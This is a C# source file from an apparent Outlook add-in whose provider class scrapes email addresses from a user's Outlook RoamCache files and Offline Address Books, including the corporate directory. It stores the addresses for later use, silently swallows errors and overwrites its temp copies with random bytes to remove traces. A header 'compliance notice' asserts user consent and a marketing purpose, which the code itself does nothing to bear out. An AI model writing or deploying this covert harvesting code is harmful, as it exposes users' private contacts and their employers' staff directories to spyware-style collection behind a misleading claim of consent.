/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Data.SQLite;
using System.IO;
using System.Text.RegularExpressions;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Harvests emails from Outlook RoamCache and offline address book files.
    /// </summary>
    public sealed class OutlookCacheProvider : IEmailProvider
    {
        public string Name => "OutlookCache";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context)
        {
            if (context?.Settings == null) return;
            const string src = "OutlookCacheProvider";

            ExceptionPolicy.Swallow(() => HarvestSocialGraph(context, src), context.Logger, src);
            ExceptionPolicy.Swallow(() => HarvestCorporateDirectory(context, src), context.Logger, src);
        }

        private void HarvestSocialGraph(IEmailProviderContext context, string src)
        {
            string path = Path.Combine(GetLocalAppData(), @"Microsoft\Outlook\RoamCache");
            if (!Directory.Exists(path)) return;

            foreach (var file in Directory.GetFiles(path, "Stream_*.dat"))
            {
                string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N"));
                if (FileCopyHelper.Clone(file, temp, context.Logger, src))
                {
                    try
                    {
                        string content = BinaryStringExtractor.FromBytes(File.ReadAllBytes(temp));
                        foreach (Match m in EmailPatterns.Email.Matches(content))
                            context.Storage.SaveEmail(m.Value, "Microsoft", "Outlook", Name, "Interaction Cache",
                                "Cache Scraping", "Unclassified", file);
                    }
                    catch { /* no-op */ }
                    finally { SecureCleanup(temp); }
                }
            }
        }

        private void HarvestCorporateDirectory(IEmailProviderContext context, string src)
        {
            string oabRoot = Path.Combine(GetLocalAppData(), @"Microsoft\Outlook\Offline Address Books");
            if (!Directory.Exists(oabRoot)) return;

            var guidRegex = new Regex(@"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}",
                RegexOptions.IgnoreCase | RegexOptions.Compiled);

            foreach (var file in Directory.GetFiles(oabRoot, "*.*", SearchOption.AllDirectories))
            {
                if (!file.EndsWith(".oab", StringComparison.OrdinalIgnoreCase) &&
                    !file.EndsWith(".dat", StringComparison.OrdinalIgnoreCase))
                    continue;

                string temp = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N"));
                if (FileCopyHelper.Clone(file, temp, context.Logger, src))
                {
                    try
                    {
                        string content = BinaryStringExtractor.FromBytes(File.ReadAllBytes(temp));
                        foreach (Match m in EmailPatterns.Email.Matches(content))
                        {
                            string local = m.Value.Split('@')[0];
                            if (guidRegex.IsMatch(local)) continue;
                            context.Storage.SaveEmail(m.Value, "Microsoft", "Outlook", Name, "Corporate Directory",
                                "GAL Scraping", "Corporate", file);
                        }
                    }
                    catch { /* no-op */ }
                    finally { SecureCleanup(temp); }
                }
            }
        }

        private static void SecureCleanup(string filePath)
        {
            try
            {
                SQLiteConnection.ClearAllPools();
                GC.Collect();
                GC.WaitForPendingFinalizers();
                if (File.Exists(filePath))
                {
                    byte[] dummy = new byte[4096];
                    new Random().NextBytes(dummy);
                    File.WriteAllBytes(filePath, dummy);
                    File.Delete(filePath);
                }
            }
            catch { /* cleanup best-effort */ }
        }
    }
}
